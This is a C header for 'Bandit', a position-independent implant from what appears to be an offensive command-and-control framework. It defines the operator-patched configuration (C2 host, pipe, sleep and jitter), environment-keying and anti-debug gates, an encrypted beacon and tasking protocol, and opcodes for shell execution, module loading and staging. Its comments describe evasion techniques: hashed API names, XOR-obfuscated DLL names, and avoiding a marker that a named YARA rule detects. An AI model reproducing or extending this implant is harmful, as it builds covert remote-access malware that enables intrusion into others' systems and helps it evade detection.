/*
 * bandit.h — Bandit mini-implant, shared types and the on-wire contract.
 *
 * Bandit is NOT a Rascal. It is a position-independent beachhead that is
 * taskable, can run BOFs through a loadable module, and can stage up to a full
 * Rascal. It never speaks libp2p: the mesh begins at its handler.
 *
 * PIC RULES — every file in this directory must obey them, and build.sh
 * enforces the ones that are mechanically checkable:
 *   R1  No initialised pointer in any global. A pointer initialiser needs an
 *       absolute relocation (ADDR64), and an absolute relocation in a flat blob
 *       is a wrong address at runtime. build.sh FAILS the build on ADDR64.
 *   R2  No switch over a dense integer range — clang lowers it to a jump table
 *       of absolute addresses. Use if/else ladders.
 *   R3  String literals ARE allowed: clang reaches them with a RIP-relative
 *       lea (REL32), and pic.ld merges .rdata into the one output section. They
 *       are allowed but not free — every literal is a string in the artifact,
 *       so API and module names go through the ror13 resolver instead (see R4).
 *   R4  No Win32 API name and no DLL name as a plaintext literal. API names are
 *       ror13 hashes; the two DLL names Bandit needs are XOR-obfuscated byte
 *       arrays decoded onto the stack. build.sh greps the blob for both.
 *   R5  bandit_entry() must be the first byte of the blob. pic.ld places
 *       .text$bandit_entry / .text.bandit_entry first and build.sh verifies
 *       the symbol resolves to offset 0.
 */
#ifndef BANDIT_H
#define BANDIT_H

typedef unsigned char      u8;
typedef unsigned short     u16;
typedef unsigned int       u32;
typedef unsigned long long u64;
typedef signed long long   i64;
typedef signed int         i32;

#define NULLPTR ((void *)0)

/* ------------------------------------------------------------------ */
/* Config block — patched by the generator (pkg/bandit)               */
/* ------------------------------------------------------------------ */

/* Deliberately NOT located by scanning for a magic value. The build emits a
 * manifest with the symbol's offset and the generator patches there, so there
 * is no fixed marker in the artifact for a memory scan to anchor on (which is
 * exactly what detection/yara/mode3_pic_stub.yar anchors on for the old
 * Mode-3 stub). `abi` is validated at runtime purely so an UNPATCHED blob
 * exits quietly instead of running with filler. */

#define BANDIT_ABI        1
#define BANDIT_HOST_MAX   96
#define BANDIT_PATH_MAX   96
#define BANDIT_PIPE_MAX   96
#define BANDIT_GATE_MAX   32

/* transport selector */
#define BANDIT_T_HTTP     0  /* WinHTTP (win) / raw TCP+HTTP (linux) */
#define BANDIT_T_LOCAL    1  /* named pipe (win) / AF_UNIX (linux)   */

/* cfg.flags */
#define BANDIT_F_JITTER   0x01
#define BANDIT_F_FALLBACK 0x02  /* try the other transport if the primary fails */

/* cfg.gate_flags — semantics mirror pkg/evasion/keying.go */
#define BANDIT_G_DOMAIN   0x01
#define BANDIT_G_NODEBUG  0x02
#define BANDIT_G_HOSTNAME 0x04
#define BANDIT_G_USERNAME 0x08

typedef struct {
    u8  abi;
    u8  transport;
    u8  flags;
    u8  gate_flags;

    u32 sleep_ms;
    u32 jitter_pct;
    u32 max_blank;        /* consecutive empty beacons before exit; 0 = never */
    u32 gate_min_ram_mb;
    u32 gate_min_cpus;

    u8  chain_head[32];   /* H(next expected token) — the C3 tasking anchor */
    u8  reg_key[32];      /* outbound (registration/result) ChaCha key       */
    u8  agent_id[16];

    u16 port;
    u16 host_len;
    u16 path_len;
    u16 pipe_len;
    u8  gate_host_len;
    u8  gate_user_len;
    u8  pad0;
    u8  pad1;

    u8  host[BANDIT_HOST_MAX];
    u8  path[BANDIT_PATH_MAX];
    u8  pipe[BANDIT_PIPE_MAX];
    u8  gate_host[BANDIT_GATE_MAX];
    u8  gate_user[BANDIT_GATE_MAX];
} bandit_cfg_t;

/* ------------------------------------------------------------------ */
/* Wire contract v1 — identical over HTTP and over the local plane    */
/* ------------------------------------------------------------------ */
/*
 * There is NO nonce field and NO random number generator in Bandit, which is
 * deliberate and load-bearing: a tiny implant has no good entropy source, and a
 * repeated ChaCha20-Poly1305 nonce under a repeated key is a total break. So
 * every frame derives its OWN key and fixes the nonce at zero. Two keys can
 * never collide because the material they are derived from cannot repeat.
 *
 * UP   (agent -> handler):
 *   [0]      1   ver = 1
 *   [1]      1   kind: 0x01 REG | 0x02 POLL | 0x03 RESULT
 *   [2..17]  16  agent_id
 *   [18..25] 8   ctr  (u64 LE, seeded from the wall clock, then incremented)
 *   [26..]   N   ChaCha20-Poly1305 ciphertext
 *   [..]     16  tag                        AAD = frame[0:26]
 *   key = SHA256(reg_key || ctr_le8 || 'U')          nonce = 12 zero bytes
 *
 * DOWN (handler -> agent):
 *   [0]      1   ver = 1
 *   [1]      1   kind: 0x11 TASK | 0x12 NOP
 *   [2..17]  16  agent_id
 *   [18..49] 32  token                      <- the hash-chain link
 *   [50..]   N   ciphertext
 *   [..]     16  tag                        AAD = frame[0:50]
 *   key = SHA256(token || 'T')                       nonce = 12 zero bytes
 *
 * ctr is seeded from the wall clock (FILETIME / CLOCK_REALTIME) rather than
 * from zero, so a RESTARTED Bandit does not replay counter values and reuse an
 * UP key. The handler accepts any ctr it has not seen.
 *
 * FRAMING. Over HTTP the frame is base64 inside JSON and Content-Length
 * delimits it. Over the LOCAL plane there is no such delimiter, so each
 * direction is prefixed with a 4-byte little-endian length:
 *
 *   [4] len (LE)  [len] frame          len == 0 downward means "no task"
 *
 * That prefix is not decoration. Without it a handler cannot know where an UP
 * frame ends — the implant keeps the connection open waiting for its reply, so
 * reading to EOF is not available — and the first version of this contract
 * omitted it and worked only because a small frame happens to arrive in one
 * read(). Found by actually standing a local-plane handler up.
 *
 * Authority (C3): a TASK is accepted only if SHA256(token) == cfg.chain_head.
 * On acceptance chain_head := token, so the token is spent and a replay fails.
 * Consequences, stated plainly:
 *   - A captured Bandit holds a SPENT head. Producing the next valid token
 *     needs a SHA-256 preimage, so capture does not yield tasking authority.
 *   - reg_key carries NO tasking authority. A PSK/reg_key leak lets an attacker
 *     read Bandit's results and impersonate it TO the handler; it does not let
 *     them run anything on the host.
 *   - The chain is ordered and finite. Tasks are serialised per agent, and the
 *     operator must re-seed before the chain is exhausted.
 */

#define BW_VER        1
#define BW_REG        0x01
#define BW_POLL       0x02
#define BW_RESULT     0x03
#define BW_TASK       0x11
#define BW_NOP        0x12

#define BW_UP_HDR     26
#define BW_DOWN_HDR   50
#define BW_TAG        16
#define BW_TOKEN      32
#define BW_KD_UP      0x55   /* 'U' */
#define BW_KD_DOWN    0x54   /* 'T' */

/* task body: [0..3] task_id LE | [4] op | [5..6] arg_len LE | [7..] arg */
#define BW_TASK_HDR   7
#define BOP_EXEC      1
#define BOP_MODLOAD   2
#define BOP_MODRUN    3
#define BOP_SLEEP     4
#define BOP_EXIT      5
#define BOP_STAGEUP   6

/* result body: [0..3] task_id LE | [4] status | [5..8] len LE | [9..] data */
#define BW_RES_HDR    9
#define BST_OK        0
#define BST_ERR       1
#define BST_NOIMPL    2

/* ------------------------------------------------------------------ */
/* Module ABI — what a loadable PIC module receives                   */
/* ------------------------------------------------------------------ */
/*
 * A module is a flat PIC blob whose entry is at offset 0 and whose signature is
 * int (*)(bandit_api_t *). The core hands it the primitives it already owns, so
 * a COFF-loader module carries no second export resolver and no allocator.
 *
 * Note what is NOT here: there is no pointer to mutable core state, because
 * BANDIT HAS NO MUTABLE GLOBALS AT ALL. Every piece of state lives on
 * bandit_entry()'s stack and travels as `ctx`. That is not tidiness — a global
 * would mean the blob writes into its own image, and a loader that maps the
 * blob RX (which loader/sc does, and which is the quieter choice) would take a
 * write fault on the first beacon. build.sh fails the build if .bss or .data
 * is non-empty.
 */
typedef struct {
    u32   abi;                                   /* BANDIT_ABI */
    void *ctx;                                   /* opaque, pass back to out() */
    void *(*resolve)(u32 mod_hash, u32 fn_hash); /* ror13 module!export; NULL on Linux */
    void  (*out)(void *ctx, const u8 *p, u64 n); /* append to the result buffer */
    void *(*alloc)(u64 n);                       /* RW pages */
    void  (*release)(void *p, u64 n);
    int   (*protect_rx)(void *p, u64 n);         /* RW -> RX, so modules stay OS-agnostic */
    const u8 *arg;
    u64   arg_len;
} bandit_api_t;

typedef int (*bandit_mod_fn)(bandit_api_t *);

/* ------------------------------------------------------------------ */
/* Core primitives (implemented per OS in win.c / lin.c)              */
/* ------------------------------------------------------------------ */

void *b_memcpy(void *d, const void *s, u64 n);
void *b_memset(void *d, int c, u64 n);
int   b_memcmp(const void *a, const void *b, u64 n);
u64   b_strlen(const char *s);

u32   ror13(const char *s);          /* case-sensitive, for export names */
u32   ror13_mod(const char *s);      /* uppercased, for module basenames */

/* os layer */
void *os_resolve(u32 mod_hash, u32 fn_hash);
void *os_alloc(u64 n);
int   os_protect_rx(void *p, u64 n);
void  os_release(void *p, u64 n);
void  os_sleep_ms(u32 ms);
void  os_exit(int code);
u64   os_tick(void);          /* wall clock, ns-ish; ctr seed + jitter source */
int   os_hostname(u8 *out, u64 cap);
int   os_username(u8 *out, u64 cap);
u32   os_pid(void);
u64   os_ram_mb(void);
u32   os_cpus(void);
int   os_debugged(void);
int   os_domain_joined(void);  /* 1 yes, 0 no, -1 cannot tell (gate is skipped) */
/* run a shell command, append stdout+stderr via out(ctx,…); 0 on success */
int   os_exec(const u8 *cmd, u64 len, void (*out)(void *, const u8 *, u64), void *ctx);

/* transport: one blocking round trip. Sends `up` (up_len) and writes any reply
 * into `dn` (cap). Returns reply length, 0 for "nothing", <0 on error. */
i64   tr_http(const bandit_cfg_t *c, const u8 *up, u64 up_len, u8 *dn, u64 cap);
i64   tr_local(const bandit_cfg_t *c, const u8 *up, u64 up_len, u8 *dn, u64 cap);

/* crypto.c */
void  sha256(const u8 *in, u64 n, u8 out[32]);
void  sha256_2(const u8 *a, u64 an, const u8 *b, u64 bn, u8 out[32]);
int   aead_seal(const u8 key[32], const u8 nonce[12], const u8 *aad, u64 aad_n,
                const u8 *pt, u64 pt_n, u8 *out /* pt_n+16 */);
int   aead_open(const u8 key[32], const u8 nonce[12], const u8 *aad, u64 aad_n,
                const u8 *ct, u64 ct_n /* includes tag */, u8 *out);

/* codec.c */
u64   b64_encode(const u8 *in, u64 n, u8 *out);
i64   b64_decode(const u8 *in, u64 n, u8 *out);
/* extract the first "<key>":"<value>" string value; returns value length */
i64   json_str(const u8 *doc, u64 n, const char *key, u8 *out, u64 cap);

#endif /* BANDIT_H */
